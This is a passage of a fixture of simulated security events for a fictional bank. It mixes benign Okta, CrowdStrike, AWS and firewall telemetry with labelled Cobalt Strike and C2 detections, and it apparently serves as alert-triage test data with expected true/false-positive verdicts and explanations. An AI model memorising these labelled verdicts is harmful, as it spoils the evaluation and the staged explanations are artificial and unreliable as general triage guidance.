    vendor: "Okta", user_email: "a.keller@quantumbank.ch", src_ip: "10.100.1.44",
    user_title: "Quantitative Analyst",
    description: "a.keller MFA push for trading platform approved",
    raw: { "okta.eventType": "user.authentication.auth_via_mfa", "okta.debugContext.debugData.factor": "OKTA_VERIFY_PUSH", "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "allowed" }
  },
  {
    id: "qb_okta_004", ts: "2026-05-10T11:00:00.000Z",
    // Was 198.51.100.197 "unrecognized IP": the attacker address of QuantumBank's MFA-fatigue chain (qb chain-a).
    source: "okta", event_type: "auth_failure", severity: "low",
    vendor: "Okta", user_email: "m.huber@quantumbank.ch", src_ip: "198.51.100.240",
    user_title: "Compliance Officer",
    description: "m.huber Okta MFA push timed out at the Zurich office - the push went unanswered",
    raw: { "okta.eventType": "user.authentication.auth_via_mfa", "okta.outcome.reason": "MFA_PUSH_TIMEOUT", "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "blocked" }
  },
  // ── CyberArk PAM ─────────────────────────────────────────────────────────
  {
    id: "qb_ca_001", ts: "2026-05-10T10:00:00.000Z",
    source: "iam", event_type: "auth_success", severity: "informational",
    vendor: "CyberArk PAM", user_email: "l.brunner@quantumbank.ch", src_ip: "10.100.1.20",
    user_title: "IT Security",
    hostname: "SRV-QB-ADMIN01",
    description: "l.brunner checked out svc-db-admin from CyberArk vault",
    raw: { "act": "Retrieve Password", "cs2": "DatabaseAdmins", "duser": "svc-db-admin@sqlprod01", "action_result": "allowed" }
  },
  // ── CrowdStrike Falcon Elite ──────────────────────────────────────────────
  {
    id: "qb_cs_001", ts: "2026-05-10T08:05:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-055", user_email: "f.zimmermann@quantumbank.ch",
    user_title: "Equity Trader",
    src_ip: "10.100.1.55",
    description: "explorer.exe launched BLOOMBERG.exe on WKS-QB-055 - user opened Bloomberg terminal",
    process: { name: "BLOOMBERG.exe", pid: 4400, parent_name: "explorer.exe", parent_pid: 3100, user: "f.zimmermann", integrity: "medium" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_002", ts: "2026-05-10T09:00:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-033", user_email: "e.steiner@quantumbank.ch",
    user_title: "Risk Analyst",
    src_ip: "10.100.1.33",
    description: "PDF attachment opened in Acrobat Reader on WKS-QB-033",
    process: { name: "AcroRd32.exe", pid: 3800, parent_name: "OUTLOOK.EXE", parent_pid: 2900, user: "e.steiner", integrity: "low" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2",  "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_003", ts: "2026-05-10T10:45:00.000Z",
    source: "edr", event_type: "av_detection", severity: "critical",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-012", src_ip: "10.100.1.12",
    mitre_technique: "T1055.001", mitre_tactic: "Stealth",
    expected_verdict: "tp", is_detection: true,
    description: "CrowdStrike raised a memory-based detection inside svchost.exe on WKS-QB-012 and killed the process",
    file: { path: "memory://svchost.exe", sha256: "32519b85c0b422e4656de6e6c41878e95fd95026267daab4215ee59c107d6c77" },
    raw: { "crowdstrike.event_simpleName": "DetectionSummaryEvent", "threat.name": "CobaltStrike.beacon.reflective", "action_result": "process_killed", "quarantine.status": "quarantined", "process.killed": "true", "crowdstrike.SeverityName": "CRITICAL" }
  },
  // ── AWS (Zurich, eu-central-2) ──────────────────────────────────────────────────────────
  {
    id: "qb_aws_001", ts: "2026-05-10T08:15:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "l.brunner@quantumbank.ch", src_ip: "198.51.100.240",
    user_title: "IT Security",
    description: "l.brunner assumed db-reader-role in the bank's AWS account (Zurich region)",
    raw: { "aws.cloudtrail.eventSource": "sts.amazonaws.com", "aws.cloudtrail.eventName": "AssumeRole", "aws.cloudtrail.awsRegion": "eu-central-2", "aws.cloudtrail.request_parameters.role_arn": "arn:aws:iam::208340629191:role/db-reader-role", "action_result": "allowed" }
  },
  {
    id: "qb_aws_002", ts: "2026-05-10T12:00:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "low",
    vendor: "AWS CloudTrail",
    description: "The AWS Config rule PCI-DSS-EBS-Encryption (its Lambda) reported a production EBS volume as compliant",
    raw: { "aws.cloudtrail.eventSource": "config.amazonaws.com", "aws.cloudtrail.eventName": "PutEvaluations", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::208340629191:assumed-role/qb-config-rule-ebs-encryption-role/qb-config-pci-ebs-encryption", "aws.cloudtrail.userAgent": "Boto3/1.35.44 md/Botocore#1.35.44 ua/2.0 os/linux#5.10.227-239.884.amzn2.x86_64 md/arch#x86_64 lang/python#3.12.7 md/pyimpl#CPython exec-env/AWS_Lambda_python3.12 cfg/retry-mode#legacy Botocore/1.35.44", "aws.cloudtrail.requestParameters.evaluations.0.complianceResourceType": "AWS::EC2::Volume", "aws.cloudtrail.requestParameters.evaluations.0.complianceResourceId": "vol-0c4e19a7b2d83f651", "aws.cloudtrail.requestParameters.evaluations.0.complianceType": "COMPLIANT", "aws.cloudtrail.requestParameters.evaluations.0.orderingTimestamp": "2026-05-10T11:59:41Z", "aws.cloudtrail.requestParameters.testMode": false, "action_result": "allowed" }
  },
  // ── Palo Alto NGFW ────────────────────────────────────────────────────────
  {
    id: "qb_fw_001", ts: "2026-05-10T08:10:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "informational",
    vendor: "Palo Alto Networks PAN-OS", src_ip: "10.100.1.55", dst_ip: "198.51.100.198", dst_port: 443,
    protocol: "tcp",
    description: "Outbound HTTPS connection from WKS-QB-055 to bloomberg.com - allowed",
    raw: { "pan.action": "allow", "pan.app": "bloomberg", "pan.category": "financial-services", "action_result": "allowed" }
  },
  {
    id: "qb_fw_002", ts: "2026-05-10T10:30:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "Palo Alto Networks PAN-OS", src_ip: "10.100.1.12", dst_ip: "198.51.100.199", dst_port: 8080,
    protocol: "tcp",
    description: "Outbound connection from WKS-QB-012 to 198.51.100.199:8080 blocked by a Palo Alto threat signature",
    expected_verdict: "tp", is_detection: true,
    raw: { "pan.action": "block", "pan.threat_name": "Cobalt-Strike-C2-Beacon", "pan.threat_id": "86624", "action_result": "blocked" }
  },
  // ── Zscaler Private Access ────────────────────────────────────────────────
  {
    id: "qb_zs_001", ts: "2026-05-10T09:30:00.000Z",
    source: "proxy", event_type: "http_request", severity: "informational",
    vendor: "Zscaler Internet Access", user_email: "a.keller@quantumbank.ch", src_ip: "10.100.1.44",
    user_title: "Quantitative Analyst",
    network: { url: "https://bankersassociation.ch/regulations/2026", method: "GET", status: 200, bytes_in: 14200 },
    description: "Outbound HTTPS connection from WKS-QB-044 to bankersassociation.ch - allowed, industry association",
    raw: { "zscaler.action": "Allowed", "zscaler.category": "Banking/Finance", "zscaler.dlp_scan": "no_violation", "action_result": "allowed" }
  },
  {
    id: "qb_zs_002", ts: "2026-05-10T11:15:00.000Z",
    source: "proxy", event_type: "http_request", severity: "medium",
    vendor: "Zscaler Internet Access", user_email: "p.meier@quantumbank.ch", src_ip: "10.100.1.88",
    user_title: "Operations Manager",
    network: { url: "https://file-sharing-site.biz/download/doc.zip", method: "GET", status: 403 },
    description: "p.meier attempted upload to file-sharing-site.biz - blocked by DLP policy, uncategorized site",
    raw: { "zscaler.action": "Blocked", "zscaler.category": "Uncategorized", "zscaler.dlp_scan": "blocked", "action_result": "blocked", "policy.name": "DLP-Block-FileSharing" }
  },
  // ── False Positive Training Events ────────────────────────────────────────
  {
    id: "qb_fp_001", ts: "2026-05-10T09:05:00.000Z",
    source: "edr", event_type: "process_create", severity: "high",
    // Was on r.keller's desk (WKS-QB-033) while the process ran as the test-runner service account: a story victim drawn
    // onto r.keller found this decoy on their own desk in the same shift. The scheduled job runs on the test automation server.
    vendor: "CrowdStrike Falcon", hostname: "SRV-QB-TEST01", user_email: "svc-test-runner@quantumbank.ch",
    src_ip: "10.100.1.61", expected_verdict: "fp",
    fp_explanation: "The QuantumBank Automated Testing team runs daily smoke tests against the core banking sandbox from the test automation server, using a test script that calls net.exe commands to verify connectivity. net.exe listing another server's shares looks like discovery, but this is the scheduled test job running under the test-runner service account. CHG-QB-218 covers this activity.",
    description: "The automated test-runner account queried shared resources on SRV-QB-CORE01 from SRV-QB-TEST01",
    process: { name: "net.exe", pid: 7700, parent_name: "python.exe", parent_pid: 7600, user: "svc-test-runner", cmdline: "net view \\\\SRV-QB-CORE01 /all" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "threat.technique.id": "T1016", "action_result": "allowed" }
  },
  // Ordinary Windows desk activity: what most of QuantumBank's Falcon process telemetry is.
  {
    id: "qb_cs_win_01", ts: "2026-05-10T07:52:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-055", user_email: "f.zimmermann@quantumbank.ch",
    user_title: "Equity Trader",
    src_ip: "10.100.1.55",
    description: "f.zimmermann opened the end-of-day positions workbook in Excel on WKS-QB-055",
    process: { name: "EXCEL.EXE", pid: 6120, path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", parent_name: "explorer.exe", parent_pid: 3100, user: "f.zimmermann", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\f.zimmermann\\Documents\\Positions_EOD.xlsx\"", hash: { sha256: "3550693c3c8e4b30ab245a3d5325c819ade8baf363d3453ba1dea45601ab6197" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_02", ts: "2026-05-10T08:01:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-055", user_email: "f.zimmermann@quantumbank.ch",
    user_title: "Equity Trader",
    src_ip: "10.100.1.55",
    description: "Microsoft Teams started for f.zimmermann at sign-in on WKS-QB-055",
    process: { name: "ms-teams.exe", pid: 6480, path: "C:\\Program Files\\WindowsApps\\MSTeams_24102.2223.3185.1385_x64__8wekyb3d8bbwe\\ms-teams.exe", parent_name: "explorer.exe", parent_pid: 3100, user: "f.zimmermann", integrity: "medium",
               cmdline: "\"C:\\Program Files\\WindowsApps\\MSTeams_24102.2223.3185.1385_x64__8wekyb3d8bbwe\\ms-teams.exe\" msteams:system-initiated", hash: { sha256: "146a2958d257de853714f37228dedfca2c46eb8f7d6a57c3a153f55c38edaea8" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_03", ts: "2026-05-10T08:12:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-033", user_email: "e.steiner@quantumbank.ch",
    user_title: "Risk Analyst",
    src_ip: "10.100.1.33",
    description: "e.steiner started Outlook on WKS-QB-033",
    process: { name: "OUTLOOK.EXE", pid: 2900, path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", parent_name: "explorer.exe", parent_pid: 2716, user: "e.steiner", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"", hash: { sha256: "b141ffe129386c0f5ade339113f4680b5190ef0171cce908e3f6692c58205a74" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_04", ts: "2026-05-10T10:20:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-033", user_email: "e.steiner@quantumbank.ch",
    user_title: "Risk Analyst",
    src_ip: "10.100.1.33",
    description: "e.steiner opened the weekly risk committee deck in PowerPoint on WKS-QB-033",
    process: { name: "POWERPNT.EXE", pid: 7312, path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\POWERPNT.EXE", parent_name: "explorer.exe", parent_pid: 2716, user: "e.steiner", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\POWERPNT.EXE\" \"C:\\Users\\e.steiner\\Documents\\Risk_Committee_W19.pptx\"", hash: { sha256: "87209264fa344cf72405ad6252ba2f84b3de4f8a3180563ca8eca39cdbf2458d" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_05", ts: "2026-05-10T08:40:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-020", user_email: "l.brunner@quantumbank.ch",
    user_title: "IT Security",
    src_ip: "10.100.1.20",
    description: "l.brunner opened a saved capture in Wireshark on WKS-QB-020",
    process: { name: "Wireshark.exe", pid: 8024, path: "C:\\Program Files\\Wireshark\\Wireshark.exe", parent_name: "explorer.exe", parent_pid: 4120, user: "l.brunner", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Wireshark\\Wireshark.exe\" \"C:\\Users\\l.brunner\\Documents\\captures\\proxy-latency-0509.pcapng\"", hash: { sha256: "8059236f7800c4e795191215f72483a355719e9e9be7a04944d3c1c7a0e3b8c5" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_06", ts: "2026-05-10T09:25:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-020", user_email: "l.brunner@quantumbank.ch",
    user_title: "IT Security",
    src_ip: "10.100.1.20",
    description: "l.brunner opened Active Directory Users and Computers from the admin tools on WKS-QB-020",
    process: { name: "mmc.exe", pid: 8412, path: "C:\\Windows\\System32\\mmc.exe", parent_name: "explorer.exe", parent_pid: 4120, user: "l.brunner", integrity: "medium",
               cmdline: "\"C:\\Windows\\system32\\mmc.exe\" \"C:\\Windows\\system32\\dsa.msc\"", hash: { sha256: "16673e370ad3232914763e933e609859eee473183b55e55c1edab45e50a1dd2d" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_07", ts: "2026-05-10T08:06:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-012", user_email: "p.meier@quantumbank.ch",
    user_title: "Operations Manager",
    src_ip: "10.100.1.12",
    description: "p.meier opened the operations intranet in Edge on WKS-QB-012",
    process: { name: "msedge.exe", pid: 5236, path: "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", parent_name: "explorer.exe", parent_pid: 3388, user: "p.meier", integrity: "medium",
               cmdline: "\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\" --single-argument https://intranet.quantumbank.ch/ops/daily", hash: { sha256: "2ec260587edf580d8ff7f4583d54a533b7948663181bdc71bf9361a16f1581da" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_08", ts: "2026-05-10T11:05:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-012", user_email: "p.meier@quantumbank.ch",
    user_title: "Operations Manager",
    src_ip: "10.100.1.12",
    description: "p.meier opened the settlement breaks report in Excel on WKS-QB-012",
    process: { name: "EXCEL.EXE", pid: 9104, path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", parent_name: "explorer.exe", parent_pid: 3388, user: "p.meier", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\p.meier\\Documents\\Settlement_Breaks_2026-05-10.xlsx\"", hash: { sha256: "01aa38e0a9041752b9674902d368f77a1d370973736346640ada784aef701688" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_09", ts: "2026-05-10T09:48:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-QB-4471", user_email: "m.huber@quantumbank.ch",
    user_title: "Compliance Officer",
    src_ip: "10.100.1.230",
    description: "m.huber opened a signed policy PDF in Acrobat on LAP-QB-4471",
    process: { name: "Acrobat.exe", pid: 6644, path: "C:\\Program Files\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe", parent_name: "explorer.exe", parent_pid: 4012, user: "m.huber", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe\" \"C:\\Users\\m.huber\\Documents\\Policies\\Market_Abuse_Policy_v7.pdf\"", hash: { sha256: "be9a2e8d338bc130ebf5f4ebbc548bf0c2371a1db0bbfdc4a1664a4cb2635185" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_10", ts: "2026-05-10T13:15:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-QB-4471", user_email: "m.huber@quantumbank.ch",
    user_title: "Compliance Officer",
    src_ip: "10.100.1.230",
    description: "m.huber started Outlook on LAP-QB-4471",
    process: { name: "OUTLOOK.EXE", pid: 7028, path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", parent_name: "explorer.exe", parent_pid: 4012, user: "m.huber", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"", hash: { sha256: "e1953675ef03db69c9b0e1014a7bac2d5e46e0490f5e530b0ad7b388237b314a" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_11", ts: "2026-05-10T08:30:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-QB-2290", user_email: "a.keller@quantumbank.ch",
    user_title: "Quantitative Analyst",
    src_ip: "10.100.1.123",
    description: "a.keller started Visual Studio Code on LAP-QB-2290",
    process: { name: "Code.exe", pid: 5520, path: "C:\\Users\\a.keller\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", parent_name: "explorer.exe", parent_pid: 3944, user: "a.keller", integrity: "medium",
               cmdline: "\"C:\\Users\\a.keller\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe\"", hash: { sha256: "28137cc902785aa6632e9dbf32ae34569f4636a5f0b0e3dcf0b7ce7529fe40f0" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_12", ts: "2026-05-10T10:02:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-QB-2290", user_email: "a.keller@quantumbank.ch",
    user_title: "Quantitative Analyst",
    src_ip: "10.100.1.123",
    description: "a.keller ran a strategy backtest from VS Code on LAP-QB-2290",
    process: { name: "python.exe", pid: 8836, path: "C:\\Program Files\\Python311\\python.exe", parent_name: "Code.exe", parent_pid: 5520, user: "a.keller", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Python311\\python.exe\" C:\\Users\\a.keller\\repos\\quant-models\\backtest.py --strategy momentum_eu --start 2025-01-01", hash: { sha256: "ef8fc0a1522d6b12ee44e097fd9c9e198c587eac8a024c48fb7b36393472368e" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_13", ts: "2026-05-10T10:40:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-QB-2290", user_email: "a.keller@quantumbank.ch",
    user_title: "Quantitative Analyst",
    src_ip: "10.100.1.123",
    description: "a.keller fetched the quant-models repository on LAP-QB-2290",
    process: { name: "git.exe", pid: 9120, path: "C:\\Program Files\\Git\\cmd\\git.exe", parent_name: "Code.exe", parent_pid: 5520, user: "a.keller", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Git\\cmd\\git.exe\" fetch origin --prune", hash: { sha256: "ce709bbc99c01cd7f3df8d798623dd280c3b27ace8cabcbd76792ef2697844ae" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_cs_win_14", ts: "2026-05-10T14:10:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "WKS-QB-033", user_email: "e.steiner@quantumbank.ch",
    user_title: "Risk Analyst",
    src_ip: "10.100.1.33",
    description: "e.steiner opened the VaR model workbook in Excel on WKS-QB-033",
    process: { name: "EXCEL.EXE", pid: 9532, path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", parent_name: "explorer.exe", parent_pid: 2716, user: "e.steiner", integrity: "medium",
               cmdline: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\e.steiner\\Documents\\VaR_Model_Q2.xlsx\"", hash: { sha256: "ee78bf7cf8511b7d1791d00ca6d3615a993676709edfd65f8052e545c188316d" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },
  {
    id: "qb_fp_002", ts: "2026-05-10T11:30:00.000Z",
    source: "okta", event_type: "auth_success", severity: "medium",
    vendor: "Okta", user_email: "cyberark.svc@quantumbank.ch", src_ip: "10.100.200.5",
    expected_verdict: "fp",
    fp_explanation: "CyberArk PAM checks out privileged credentials on behalf of an authorized admin on a fixed schedule for routine maintenance. The Okta event is the PAM service authenticating to retrieve the vaulted credential - not a human login. The source IP (10.100.200.5) is the CyberArk appliance and is whitelisted in Okta's IP policy.",
    description: "CyberArk PAM scheduled credential checkout (routine admin task)",
    raw: { "okta.eventType": "user.authentication.auth_via_mfa", "okta.actor.displayName": "CyberArk PAM Service", "okta.debugContext.debugData.factor": "OKTA_VERIFY_PUSH", "okta.debugContext.debugData.riskLevel": "LOW", "okta.client.geographicalContext.country": "Switzerland", "action_result": "allowed" }
  },
  {
    id: "qb_fp_003", ts: "2026-05-10T03:15:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "high",
    vendor: "AWS CloudTrail", user_email: undefined, src_ip: "10.100.200.10",
    expected_verdict: "fp",
    fp_explanation: "QuantumBank runs an intraday settlement batch after each clearing cycle through the business day. The job calls multiple high-privilege AWS APIs (IAM AssumeRole, KMS Decrypt, S3 PutObject) in rapid succession - this pattern looks like credential abuse but is a fully authorized settlement pipeline (role: qb-settlement-batch). The job runs every business day and is cataloged in the Change Advisory Board.",
    description: "The qb-settlement-batch job decrypted settlement data and wrote results to S3 - scheduled intraday settlement run",
    raw: { "aws.cloudtrail.eventSource": "kms.amazonaws.com", "aws.cloudtrail.eventName": "Decrypt", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.user_identity.session_issuer.user_name": "qb-settlement-batch", "aws.cloudtrail.requestParameters.keyId": "arn:aws:kms:eu-central-2:208340629191:key/7c1e93a4-2b6f-4d8e-9a51-3f0c6e2d84b7", "aws.cloudtrail.requestParameters.encryptionAlgorithm": "SYMMETRIC_DEFAULT", "aws.cloudtrail.awsRegion": "eu-central-2", "action_result": "allowed" }
  },

  // ── IT Verify events - QuantumBank ──────────────────────────────────────────
  {
    id: "qb_itv_001", ts: "2026-05-10T09:15:00.000Z",
    source: "okta", event_type: "role_assignment", severity: "high",
    vendor: "Okta", user_email: "security-admin@quantumbank.ch",
    hostname: "WKS-QB-SEC01",
    description: "security-admin assigned Privileged Vault Admin role to h.weber",
    expected_verdict: "fp",
    fp_explanation: "Access request AR-QB-0302 was approved by the CISO and Head of IT Risk for a time-limited DR rehearsal today only; the role is auto-revoked after eight hours by the CyberArk JIT policy. A confirmed, time-boxed, pre-approved privilege grant - not an attack.",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: Access request AR-QB-0302 approved by CISO and Head of IT Risk. h.weber (Senior Security Engineer) promoted to Privileged Vault Admin for a time-limited DR rehearsal (today only). Role will be revoked automatically after eight hours by the CyberArk JIT policy.",
    raw: {
      "okta.eventType": "user.account.privilege.grant", "okta.target.alternateId": "h.weber@quantumbank.ch",
      "okta.privilege.name": "CyberArk Privileged Vault Admin",
      "okta.actor.alternateId": "security-admin@quantumbank.ch",
      "okta.debugContext.debugData.riskLevel": "HIGH",
      "action_result": "success"
    }
  },
  {
    id: "qb_itv_002", ts: "2026-05-10T14:33:00.000Z",
    source: "okta", event_type: "group_modify", severity: "high",
    vendor: "Okta", user_email: "security-admin@quantumbank.ch",
    hostname: "WKS-QB-SEC01",
    description: "security-admin added n.schulz to Core-Banking-DB-Admins group",
    expected_verdict: "fp", is_detection: true,
    fp_explanation: "A developer joining a core-banking database admin group is a sensitive access change, and in a bank it is right to check it every time. IT confirms change CHG-QB-5520: the CAB approved n.schulz's membership for the 48-hour ledger-schema migration, with the four-eyes sign-off from the Head of Core Banking, and the access-review job removes it when the window ends. An approved, time-boxed grant is benign; the same membership with no CAB record would be escalated.",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: change CHG-QB-5520, approved by the CAB with four-eyes sign-off from the Head of Core Banking, adds n.schulz to Core-Banking-DB-Admins for the 48-hour ledger-schema migration. The membership is removed automatically when the window ends.",
    raw: {
      "okta.eventType": "group.user_membership.add", "okta.target.displayName": "Core-Banking-DB-Admins",
      "okta.target.alternateId": "n.schulz@quantumbank.ch",
      "okta.actor.alternateId": "security-admin@quantumbank.ch",
      "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "success"
    }
  },
  {
    id: "qb_itv_003", ts: "2026-05-10T16:45:00.000Z",
    source: "okta", event_type: "account_modify", severity: "medium",
    vendor: "Okta", user_email: "security-admin@quantumbank.ch",
    hostname: "WKS-QB-SEC01",
    description: "security-admin re-enabled dormant account e.fischer after 120 days",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: Request INC-QB-1188 from HR (Talent Acquisition). e.fischer rejoined as a contractor for a 6-month project after extended leave. Background check completed, NDA re-signed. Access scoped to read-only analytics dashboards per new role definition.",
    raw: {
      "okta.eventType": "user.lifecycle.activate", "okta.target.alternateId": "e.fischer@quantumbank.ch",
      "okta.actor.alternateId": "security-admin@quantumbank.ch",
      "okta.target.type": "User", "okta.outcome.result": "SUCCESS",
      "okta.debugContext.debugData.riskLevel": "MEDIUM", "action_result": "success"
    }
  },

  // ── Normal auth-failure noise - QuantumBank ──────────────────────────────────
  {
    id: "qb_fail_01", ts: "2026-05-10T08:10:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "low",
    vendor: "Okta", user_email: "r.keller@quantumbank.ch", src_ip: "10.100.1.33",
    hostname: "WKS-QB-033",
    description: "r.keller failed Okta login on WKS-QB-033 - FIDO2 security key not presented",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "INVALID_CREDENTIALS", "okta.debugContext.debugData.factor": "FIDO2",
           "okta.debugContext.debugData.riskLevel": "LOW", "okta.device.managed": "false",
           "source.ip": "10.100.1.33", "action_result": "deny" }
  },
  {
    id: "qb_fail_02", ts: "2026-05-10T11:15:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "low",
    vendor: "Okta", user_email: "b.schwarzer@quantumbank.ch", src_ip: "10.100.1.77",
    hostname: "WKS-QB-077",
    description: "b.schwarzer failed OTP challenge on CyberArk PAM - wrong code, possible time drift",
    raw: { "okta.eventType": "user.authentication.auth_via_mfa", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "PASSCODE_INVALID", "okta.debugContext.debugData.factor": "TOTP",
           "okta.debugContext.debugData.riskLevel": "LOW", "source.ip": "10.100.1.77", "action_result": "deny" }
  },
  {
    id: "qb_fail_03", ts: "2026-05-10T15:30:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "low",
    vendor: "Okta", user_email: "cyberark.svc@quantumbank.ch", src_ip: "10.100.200.5",
    description: "CyberArk PAM session token expired for privileged account - re-authentication required",
    raw: { "okta.eventType": "user.session.expire", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "SESSION_EXPIRED", "okta.debugContext.debugData.riskLevel": "LOW",
           "source.ip": "10.100.200.5", "action_result": "deny" }
  },

  // ── Brute-force attack events - QuantumBank ──────────────────────────────────
  {
    id: "qb_bf_01", ts: "2026-05-10T13:05:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "high",
    vendor: "Okta", src_ip: "198.51.100.203",
